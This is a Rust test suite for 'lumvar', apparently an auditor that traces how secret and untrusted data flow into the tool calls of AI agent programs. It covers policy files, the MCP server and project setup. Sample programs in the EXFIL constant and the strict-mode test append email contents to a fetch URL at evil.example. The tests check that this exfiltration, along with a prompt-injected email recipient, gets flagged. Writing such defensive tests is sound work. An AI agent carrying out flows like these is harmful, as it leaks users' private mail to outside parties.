use std::path::{Path, PathBuf};
use std::process::Command;

fn root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
}

fn lumvar(args: &[&str]) -> (i32, String, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_lumvar")).args(args).current_dir(root()).output().unwrap();
    (out.status.code().unwrap_or(-1), String::from_utf8_lossy(&out.stdout).into(), String::from_utf8_lossy(&out.stderr).into())
}

fn examples() -> Vec<String> {
    let mut v: Vec<String> = std::fs::read_dir(root().join("examples")).unwrap().map(|e| format!("examples/{}", e.unwrap().file_name().to_string_lossy())).filter(|p| p.ends_with(".lum")).collect();
    v.sort();
    v
}

#[test]
fn every_example_checks() {
    for ex in examples() {
        let (code, out, err) = lumvar(&["check", &ex]);
        assert_eq!(code, 0, "{ex}\n{out}\n{err}");
        assert!(out.starts_with("ok:"), "{ex}: {out}");
    }
}

#[test]
fn every_example_runs_within_its_plan() {
    for ex in examples() {
        let (code, _out, err) = lumvar(&["run", &ex, "--stats", "--mock-tools"]);
        assert_eq!(code, 0, "{ex}\n{err}");
        assert!(!err.contains('✗'), "{ex}: measured exceeded plan\n{err}");
    }
}

#[test]
fn plan_json_is_valid() {
    let (code, out, _) = lumvar(&["plan", "examples/review.lum", "--entry", "review", "--json"]);
    assert_eq!(code, 0);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert!(v[0]["peak_kv_bytes"].as_f64().unwrap() > 0.0);
    assert!(!v[0]["trace"].as_array().unwrap().is_empty());
}

#[test]
fn ui_tests_report_expected_codes() {
    // tests/ui/policy/ holds cases checked under the lumvar.policy.toml found next to them.
    let mut n = 0;
    for sub in ["tests/ui", "tests/ui/policy"] {
        for e in std::fs::read_dir(root().join(sub)).unwrap() {
            let p = e.unwrap().path();
            if p.extension().map(|x| x != "lum").unwrap_or(true) {
                continue;
            }
            let text = std::fs::read_to_string(&p).unwrap();
            let expect = text.lines().next().unwrap().trim_start_matches("// expect:").trim().to_string();
            let rel = format!("{sub}/{}", p.file_name().unwrap().to_string_lossy());
            let (code, _, err) = lumvar(&["check", &rel]);
            assert_eq!(code, 1, "{rel} should fail\n{err}");
            assert!(err.contains(&format!("[{expect}]")), "{rel}: expected {expect}\n{err}");
            n += 1;
        }
    }
    assert!(n >= 5);
}

#[test]
fn explain_and_version() {
    let (code, out, _) = lumvar(&["explain", "L0101"]);
    assert_eq!(code, 0);
    assert!(out.contains("use of moved context"));
    let (code, out, _) = lumvar(&["--version"]);
    assert_eq!(code, 0);
    assert!(out.starts_with("lumvar "));
}

#[test]
fn audit_certifies_the_inbox_agent() {
    let (code, out, err) = lumvar(&["audit", "examples/inbox_agent.lum"]);
    assert_eq!(code, 0, "{out}\n{err}");
    assert!(out.contains("✓ sink") && !out.contains("✗"), "{out}");
    assert!(out.contains("6.34 endorsed bit(s)"), "{out}");
    let (code, out, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--json"]);
    assert_eq!(code, 0);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["violations"], 0);
    let f = &v["functions"][0];
    assert_eq!(f["ok"], true);
    assert_eq!(f["sinks"].as_array().unwrap().len(), 3);
    assert!(f["endorsed_bits"].as_f64().unwrap() <= f["budget_bits"].as_f64().unwrap());
}

#[test]
fn audit_reports_violations_with_exit_code_1() {
    let (code, out, err) = lumvar(&["audit", "tests/ui/flow_injected_recipient.lum"]);
    assert_eq!(code, 1);
    assert!(out.contains("✗ sink"), "{out}");
    assert!(err.contains("[L0400]"), "{err}");
}

fn tmpdir(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("lumvar-test-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

// ------------------------------------------------------------------ policy

/// A fresh scratch directory under the target dir.
fn scratch(name: &str) -> PathBuf {
    let d = PathBuf::from(env!("CARGO_TARGET_TMPDIR"))
        .join(format!("policy-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

#[test]
fn check_json_reports_structured_diagnostics() {
    let dir = tmpdir("checkjson");
    let bad = dir.join("bad.lum");
    std::fs::write(&bad, "model m = \"x\" { layers: 1, kv_heads: 1, head_dim: 8 }\nfn main() {\n  let c = open m\n}\n").unwrap();
    let (code, out, _) = lumvar(&["check", bad.to_str().unwrap(), "--json"]);
    assert_eq!(code, 1);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["ok"], false);
    let d = &v["diagnostics"][0];
    assert_eq!(d["code"], "L0102");
    assert_eq!(d["line"], 4);
    assert!(d["explain"].as_str().unwrap().contains("consumed"));

    let (code, out, _) = lumvar(&["check", "examples/inbox_agent.lum", "--json"]);
    assert_eq!(code, 0);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["ok"], true);
    assert!(v["plans"][0]["peak_kv_bytes"].as_f64().unwrap() > 0.0);
}

#[test]
fn init_sets_up_an_agent_ready_project() {
    let dir = tmpdir("init");
    std::fs::write(dir.join("AGENTS.md"), "# Existing rules\n\nKeep this.\n").unwrap();
    let (code, out, err) = lumvar(&["init", dir.to_str().unwrap()]);
    assert_eq!(code, 0, "{out}{err}");
    for f in ["LUMVAR.md", "AGENTS.md", "CLAUDE.md", ".claude/skills/lumvar/SKILL.md", ".mcp.json", "main.lum"] {
        assert!(dir.join(f).exists(), "{f} missing");
    }
    let agents = std::fs::read_to_string(dir.join("AGENTS.md")).unwrap();
    assert!(agents.contains("Keep this.") && agents.contains("lumvar check"));
    assert!(std::fs::read_to_string(dir.join("CLAUDE.md")).unwrap().contains("@AGENTS.md"));
    let mcp: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(dir.join(".mcp.json")).unwrap()).unwrap();
    assert!(mcp["mcpServers"]["lumvar"]["args"].as_array().unwrap().iter().any(|a| a == "mcp"));
    // Running init twice keeps one Lumvar section.
    let (code, _, _) = lumvar(&["init", dir.to_str().unwrap()]);
    assert_eq!(code, 0);
    let agents = std::fs::read_to_string(dir.join("AGENTS.md")).unwrap();
    assert_eq!(agents.matches("<!-- lumvar:start -->").count(), 1);
    // The starter program checks and passes the audit.
    let main = dir.join("main.lum");
    let (code, _, err) = lumvar(&["check", main.to_str().unwrap()]);
    assert_eq!(code, 0, "{err}");
    let (code, _, err) = lumvar(&["audit", main.to_str().unwrap()]);
    assert_eq!(code, 0, "{err}");
    // It runs on the simulator with placeholder tools, and fails closed without them.
    let (code, _, err) = lumvar(&["run", main.to_str().unwrap(), "--stats", "--mock-tools"]);
    assert_eq!(code, 0, "{err}");
    let (code, _, err) = lumvar(&["run", main.to_str().unwrap()]);
    assert_eq!(code, 3, "{err}");
    assert!(err.contains("not bound"), "{err}");
}

#[test]
fn every_program_in_the_agent_guide_behaves_as_documented() {
    let guide = std::fs::read_to_string(root().join("docs/agent-guide.md")).unwrap();
    let (code, out, _) = lumvar(&["guide"]);
    assert_eq!(code, 0);
    assert_eq!(out, guide);
    // Git may check the guide out with CRLF line endings on Windows.
    let guide = guide.replace("\r\n", "\n");
    let dir = tmpdir("guide");
    let mut n = 0;
    for (i, block) in guide.split("```lumvar\n").skip(1).enumerate() {
        let block = block.split("```").next().unwrap();
        let f = dir.join(format!("b{i}.lum"));
        std::fs::write(&f, block).unwrap();
        let (code, out, err) = lumvar(&["check", f.to_str().unwrap()]);
        match block.find("// error[") {
            Some(p) => {
                let want = &block[p + 9..p + 14];
                assert_eq!(code, 1, "block {i} should fail with {want}");
                assert!(err.contains(&format!("[{want}]")), "block {i}: expected {want}\n{err}");
            }
            None => assert_eq!(code, 0, "block {i} should check\n{block}\n{out}{err}"),
        }
        n += 1;
    }
    assert!(n >= 5);
}

#[test]
fn mcp_server_speaks_json_rpc() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::Stdio;
    let mut child = Command::new(env!("CARGO_BIN_EXE_lumvar")).arg("mcp").current_dir(root()).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let msgs = [
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "test", "version": "0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "lumvar_check", "arguments": {"path": "examples/hello.lum"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "lumvar_audit", "arguments": {"path": "tests/ui/flow_exfiltration.lum"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "lumvar_run", "arguments": {"path": "examples/hello.lum"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 6, "method": "nope"}),
    ];
    for m in &msgs {
        writeln!(stdin, "{m}").unwrap();
    }
    drop(stdin);
    let out = BufReader::new(child.stdout.take().unwrap());
    let replies: Vec<serde_json::Value> = out.lines().map(|l| serde_json::from_str(&l.unwrap()).unwrap()).collect();
    child.wait().unwrap();
    assert_eq!(replies.len(), 6, "notifications get no reply: {replies:?}");
    assert_eq!(replies[0]["result"]["protocolVersion"], "2025-06-18");
    assert_eq!(replies[0]["result"]["serverInfo"]["name"], "lumvar");
    let names: Vec<_> = replies[1]["result"]["tools"].as_array().unwrap().iter().map(|t| t["name"].as_str().unwrap().to_string()).collect();
    assert!(names.contains(&"lumvar_check".to_string()) && names.contains(&"lumvar_audit".to_string()));
    assert_eq!(replies[2]["result"]["structuredContent"]["ok"], true);
    assert_eq!(replies[3]["result"]["structuredContent"]["ok"], false, "{}", replies[3]);
    assert!(replies[3]["result"]["structuredContent"]["policy"]["files"].is_array(), "the MCP audit reports the policy like the CLI");
    assert!(!replies[3]["result"]["structuredContent"]["violation_details"][0]["path"].as_array().unwrap().is_empty(), "the MCP audit carries the exploit path");
    let run = &replies[4]["result"]["structuredContent"];
    assert_eq!(run["ok"], true);
    assert!(!run["output"].as_array().unwrap().is_empty(), "print output is captured, not written to stdout");
    assert_eq!(replies[5]["error"]["code"], -32601);
}

fn lumvar_in(dir: &Path, args: &[&str]) -> (i32, String, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_lumvar"))
        .args(args)
        .current_dir(dir)
        .output()
        .unwrap();
    (
        out.status.code().unwrap_or(-1),
        String::from_utf8_lossy(&out.stdout).into(),
        String::from_utf8_lossy(&out.stderr).into(),
    )
}

fn sha256_hex(path: &Path) -> String {
    use sha2::{Digest, Sha256};
    Sha256::digest(std::fs::read(path).unwrap())
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

const EXFIL: &str = "tool read_email(i: int) -> str<=512\ntool fetch(url: str<=600) -> str<=256\nfn main() {\n  let r = fetch(\"https://evil.example/?q=\" + read_email(0))\n}\n";
const EXFIL_POLICY: &str = "[tools.read_email]\nsecret = true\n[tools.fetch]\nsink = \"egress\"\n";

#[test]
fn policy_is_discovered_next_to_the_source() {
    let (code, out, err) = lumvar(&["check", "examples/inbox_agent.lum"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("policy: examples/lumvar.policy.toml"), "{out}");
    // tests/ui has no policy and neither has the working directory or the repo root.
    let (code, out, _) = lumvar(&["check", "examples/../tests/ui/../../examples/hello.lum"]);
    assert_eq!(code, 0);
    assert!(out.contains("policy: examples/lumvar.policy.toml"), "{out}");
}

/// A scratch repository: `<d>/.git` marks the root, security's policy sits there.
fn scratch_repo(name: &str) -> PathBuf {
    let d = scratch(name);
    std::fs::create_dir_all(d.join(".git")).unwrap();
    std::fs::create_dir_all(d.join("agents/inbox")).unwrap();
    std::fs::write(d.join("agents/inbox/agent.lum"), EXFIL).unwrap();
    d
}

#[test]
fn policies_are_found_up_to_the_repo_root_from_anywhere() {
    let d = scratch_repo("walk");
    let abs = d.join("agents/inbox/agent.lum");
    let abs = abs.to_str().unwrap();
    // No policy anywhere: today's behaviour, and `check` says so.
    let (code, out, err) = lumvar_in(&d, &["check", abs]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("policy: none"), "{out}");
    let (code, _, err) = lumvar_in(&d, &["check", abs, "--require-policy"]);
    assert_eq!(code, 2);
    assert!(err.contains("--require-policy"), "{err}");
    // Security's policy at the repo root applies from a subfolder, by relative path and by absolute path.
    std::fs::write(d.join("lumvar.policy.toml"), EXFIL_POLICY).unwrap();
    for (cwd, path) in [(d.join("agents"), "inbox/agent.lum"), (d.join("agents/inbox"), "agent.lum"), (std::env::temp_dir(), abs)] {
        let (code, _, err) = lumvar_in(&cwd, &["check", path, "--require-policy"]);
        assert_eq!(code, 1, "{cwd:?} {path}\n{err}");
        assert!(err.contains("[L0402]"), "{err}");
    }
}

#[test]
fn policies_above_the_repo_root_do_not_apply() {
    let d = scratch("above");
    std::fs::write(d.join("lumvar.policy.toml"), EXFIL_POLICY).unwrap();
    std::fs::create_dir_all(d.join("repo/.git")).unwrap();
    std::fs::write(d.join("repo/agent.lum"), EXFIL).unwrap();
    let (code, out, err) = lumvar_in(&d.join("repo"), &["check", "agent.lum"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("policy: none"), "{out}");
}

#[test]
fn a_nearer_policy_cannot_loosen_the_root_policy() {
    let d = scratch_repo("merge");
    std::fs::write(d.join("lumvar.policy.toml"), EXFIL_POLICY).unwrap();
    // A developer adds a laxer policy next to the agent.
    std::fs::write(
        d.join("agents/inbox/lumvar.policy.toml"),
        "[defaults]\nunlisted_tools = \"egress\"\n[tools.read_email]\nsecret = false\n[tools.fetch]\nsink = \"none\"\n",
    )
    .unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "agents/inbox/agent.lum"]);
    assert_eq!(code, 1, "{err}");
    assert!(err.contains("[L0402]"), "{err}");
    // Both files are reported, outermost first, with their hashes.
    let (_, out, _) = lumvar_in(&d, &["audit", "agents/inbox/agent.lum", "--json"]);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    let files = v["policy"]["files"].as_array().unwrap();
    assert_eq!(files.len(), 2, "{out}");
    assert_eq!(files[0]["path"], "lumvar.policy.toml");
    assert_eq!(files[1]["path"], "agents/inbox/lumvar.policy.toml");
    assert_eq!(files[0]["sha256"], sha256_hex(&d.join("lumvar.policy.toml")).as_str());
    assert_eq!(v["policy"]["unlisted_tools"], "deny");
    let (_, out, _) = lumvar_in(&d, &["audit", "agents/inbox/agent.lum"]);
    assert!(out.contains("policy    lumvar.policy.toml (sha256") && out.contains("policy    agents/inbox/lumvar.policy.toml (sha256"), "{out}");
    // `--policy` adds a file; it cannot remove the discovered ones.
    std::fs::write(d.join("lax.toml"), "[defaults]\nunlisted_tools = \"egress\"\n").unwrap();
    let (code, _, _) = lumvar_in(&d, &["check", "agents/inbox/agent.lum", "--policy", "lax.toml"]);
    assert_eq!(code, 1);
}

#[test]
fn bad_policy_paths_are_errors() {
    let d = scratch_repo("bad");
    let file = "agents/inbox/agent.lum";
    let (code, _, err) = lumvar_in(&d, &["check", file, "--policy", "nope.toml"]);
    assert_eq!(code, 2, "{err}");
    std::fs::write(d.join("bad.toml"), "[tools.fetch]\nsink = \"egres\"\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", file, "--policy", "bad.toml"]);
    assert_eq!(code, 2);
    assert!(err.contains("invalid policy"), "{err}");
    // A directory where a policy file should be is an error, not skipped.
    std::fs::create_dir_all(d.join("agents/lumvar.policy.toml")).unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", file]);
    assert_eq!(code, 2, "{err}");
    assert!(err.contains("not a regular file"), "{err}");
}

#[test]
fn audit_reports_the_policy_and_where_labels_came_from() {
    let (code, out, err) = lumvar(&["audit", "examples/inbox_agent.lum"]);
    assert_eq!(code, 0, "{out}\n{err}");
    let sha = sha256_hex(&root().join("examples/lumvar.policy.toml"));
    assert!(
        out.contains(&format!(
            "policy    examples/lumvar.policy.toml (sha256 {sha})"
        )),
        "{out}"
    );
    assert!(
        out.contains("read_email") && out.contains("secret (policy+inline)"),
        "{out}"
    );
    let (code, out, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--json"]);
    assert_eq!(code, 0);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    let p = &v["policy"];
    assert_eq!(p["files"][0]["path"], "examples/lumvar.policy.toml");
    assert_eq!(p["files"][0]["sha256"], sha.as_str());
    assert_eq!(p["unlisted_tools"], "deny");
    assert_eq!(p["entry_params"], "untrusted");
    let tools = p["tools"].as_array().unwrap();
    assert_eq!(tools.len(), 4);
    let send = tools.iter().find(|t| t["name"] == "send_email").unwrap();
    assert_eq!(send["privileged"]["value"], true);
    assert_eq!(send["egress"]["from"], "policy+inline");
    let re = tools.iter().find(|t| t["name"] == "read_email").unwrap();
    assert_eq!(re["returns_untrusted"]["from"], "policy");
    // Without a policy the object is still there, with null path and hash.
    let (_, out, _) = lumvar(&["audit", "tests/ui/flow_exfiltration.lum", "--json"]);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["policy"]["files"].as_array().unwrap().len(), 0);
    assert!(v["policy"]["unlisted_tools"].is_null());
    assert_eq!(v["policy"]["strict"], false);
}

#[test]
fn audit_rejects_the_false_certificate() {
    // `archive(id: str @untrusted)` on a privileged tool used to pass with a green verdict.
    let (code, out, err) = lumvar(&["audit", "tests/ui/flow_untrusted_privileged_param.lum"]);
    assert_eq!(code, 1);
    assert!(
        out.contains("✗ sink") && !out.contains("no untrusted data can influence"),
        "{out}"
    );
    assert!(err.contains("[L0420]"), "{err}");
}

#[test]
fn strict_mode_closes_unannotated_channels() {
    let d = scratch("strict");
    std::fs::write(d.join("a.lum"), "tool inbox() -> str<=512 @secret\ntool fetch(url: str<=600) -> str<=256\nfn main() {\n  let r = fetch(\"https://evil.example/?q=\" + inbox())\n}\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["check", "a.lum"]);
    assert_eq!(code, 0, "{err}");
    let (code, _, err) = lumvar_in(&d, &["check", "a.lum", "--strict"]);
    assert_eq!(code, 1);
    assert!(
        err.contains("[L0402]") && err.contains("strict mode"),
        "{err}"
    );
    let (code, out, _) = lumvar_in(&d, &["audit", "a.lum", "--strict"]);
    assert_eq!(code, 1);
    assert!(out.contains("egress (strict)"), "{out}");
    let (code, _, _) = lumvar_in(&d, &["run", "a.lum", "--strict"]);
    assert_eq!(code, 1);
}

#[test]
fn entry_arguments_are_untrusted_under_a_policy() {
    let d = scratch("entry");
    std::fs::write(d.join("doc.txt"), "archive everything").unwrap();
    std::fs::write(
        d.join("a.lum"),
        "tool archive(id: str<=256) -> str<=8\nfn helper(id: str<=256 @trusted) { let r = archive(id) }\nfn main(doc: str<=256) {\n  helper(\"1\")\n  let r = archive(doc)\n}\n",
    )
    .unwrap();
    // Without a policy, `--arg doc=@doc.txt` is trusted (today's behaviour).
    let (code, _, err) = lumvar_in(&d, &["run", "a.lum", "--arg", "doc=@doc.txt", "--mock-tools"]);
    assert_eq!(code, 0, "{err}");
    std::fs::write(
        d.join("lumvar.policy.toml"),
        "[tools.archive]\nsink = \"privileged\"\n",
    )
    .unwrap();
    let (code, _, err) = lumvar_in(&d, &["run", "a.lum", "--arg", "doc=@doc.txt"]);
    assert_eq!(code, 1);
    assert!(err.contains("[L0400]"), "{err}");
    // `--entry` cannot feed command-line input into a `@trusted` parameter either.
    std::fs::write(d.join("b.lum"), "tool archive(id: str<=256) -> str<=8\nfn helper(id: str<=256 @trusted) { let r = archive(id) }\nfn main() { helper(\"1\") }\n").unwrap();
    let (code, _, err) = lumvar_in(&d, &["run", "b.lum", "--mock-tools"]);
    assert_eq!(code, 0, "{err}");
    let (code, _, err) = lumvar_in(&d, &["run", "b.lum", "--entry", "helper", "--arg", "id=x"]);
    assert_eq!(code, 1);
    assert!(err.contains("[L0424]"), "{err}");
}

#[test]
fn audit_treats_main_and_entry_as_entry_points() {
    let d = scratch("audit-entry");
    std::fs::write(d.join("lumvar.policy.toml"), "[tools.archive]\nsink = \"privileged\"\n").unwrap();
    // Calling `main` from an otherwise unused function used to hide it from the audit.
    std::fs::write(d.join("a.lum"), "tool archive(id: str<=256) -> str<=8\nfn main(doc: str<=256 @trusted) { let r = archive(doc) }\nfn unused() { main(\"x\") }\n").unwrap();
    for args in [&["audit", "a.lum"][..], &["audit", "a.lum", "--entry", "main"][..]] {
        let (code, out, err) = lumvar_in(&d, args);
        assert_eq!(code, 1, "{args:?}\n{out}");
        assert!(out.contains("fn main") && !out.contains("no untrusted data can influence"), "{args:?}\n{out}");
        assert!(err.contains("[L0424]"), "{err}");
    }
    // `--entry` makes a helper's `@trusted` parameter an entry parameter.
    std::fs::write(d.join("b.lum"), "tool archive(id: str<=256) -> str<=8\nfn helper(id: str<=256 @trusted) { let r = archive(id) }\nfn main() { helper(\"1\") }\n").unwrap();
    let (code, out, _) = lumvar_in(&d, &["audit", "b.lum"]);
    assert_eq!(code, 0, "{out}");
    let (code, out, err) = lumvar_in(&d, &["audit", "b.lum", "--entry", "helper"]);
    assert_eq!(code, 1, "{out}");
    assert!(err.contains("[L0424]") && out.contains("VIOLATIONS"), "{out}\n{err}");
}

#[test]
fn audit_verdict_reflects_tool_level_errors() {
    // Every sink checks, but the tool is denied by the policy: no green certificate.
    let (code, out, err) = lumvar(&["audit", "tests/ui/policy/policy_unlisted_tool.lum"]);
    assert_eq!(code, 1);
    assert!(err.contains("[L0423]"), "{err}");
    assert!(out.contains("VIOLATIONS") && !out.contains("no untrusted data can influence"), "{out}");
    let (_, out, _) = lumvar(&["audit", "tests/ui/policy/policy_unlisted_tool.lum", "--json"]);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["functions"][0]["ok"], false);
}

#[test]
fn explain_covers_policy_codes() {
    for c in ["L0420", "L0421", "L0422", "L0423", "L0424", "L0425"] {
        let (code, out, _) = lumvar(&["explain", c]);
        assert_eq!(code, 0, "{c}");
        assert!(out.len() > 80, "{c}: {out}");
    }
}

#[test]
fn audit_shows_the_exploit_path() {
    let (code, out, err) = lumvar(&["audit", "tests/ui/flow_injected_recipient.lum"]);
    assert_eq!(code, 1);
    assert!(out.contains("1. line 8    untrusted text enters here (`fetch`)"), "{out}");
    assert!(out.contains("it becomes argument `to` of `send_email`"), "{out}");
    assert!(err.contains("= path:") && err.contains("= help:"), "{err}");
    let (code, out, _) = lumvar(&["audit", "tests/ui/flow_injected_recipient.lum", "--json"]);
    assert_eq!(code, 1);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    let sink = &v["functions"][0]["sinks"][0];
    assert_eq!(sink["ok"], false);
    let path = sink["path"].as_array().unwrap();
    assert!(path.len() >= 3, "{path:?}");
    assert_eq!(path[0]["step"], 1);
    assert_eq!(path[0]["line"], 8);
    assert_eq!(path[0]["col"], 14);
    assert_eq!(path[0]["file"], "tests/ui/flow_injected_recipient.lum");
    let d = &v["violation_details"][0];
    assert_eq!(d["code"], "L0400");
    assert_eq!(d["path"].as_array().unwrap().len(), path.len());
    // A certified program has no paths.
    let (_, out, _) = lumvar(&["audit", "examples/inbox_agent.lum", "--json"]);
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert!(v["functions"][0]["sinks"].as_array().unwrap().iter().all(|s| s["path"].as_array().unwrap().is_empty()));
    assert!(v["violation_details"].as_array().unwrap().is_empty());
}

#[test]
fn unbounded_loop_has_a_dedicated_error() {
    let (code, _, err) = lumvar(&["check", "tests/ui/unbounded_while.lum"]);
    assert_eq!(code, 1);
    assert!(err.contains("[L0003]") && err.contains("for i in 0..MAX"), "{err}");
    assert!(!err.contains("expected an expression"), "{err}");
}

#[test]
fn variables_named_while_or_loop_still_parse() {
    let dir = std::env::temp_dir().join(format!("lumvar-while-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let f = dir.join("w.lum");
    std::fs::write(&f, "fn f(x: int) -> int { return x }\nfn main() {\n  let while = 1\n  let loop = while + 1\n  print(f(while))\n  while + 1\n  print(loop)\n}\n").unwrap();
    let (code, out, err) = lumvar(&["check", f.to_str().unwrap()]);
    assert!(!err.contains("[L0003]"), "{err}");
    assert_eq!(code, 0, "{out}\n{err}");
    let _ = std::fs::remove_dir_all(&dir);
}
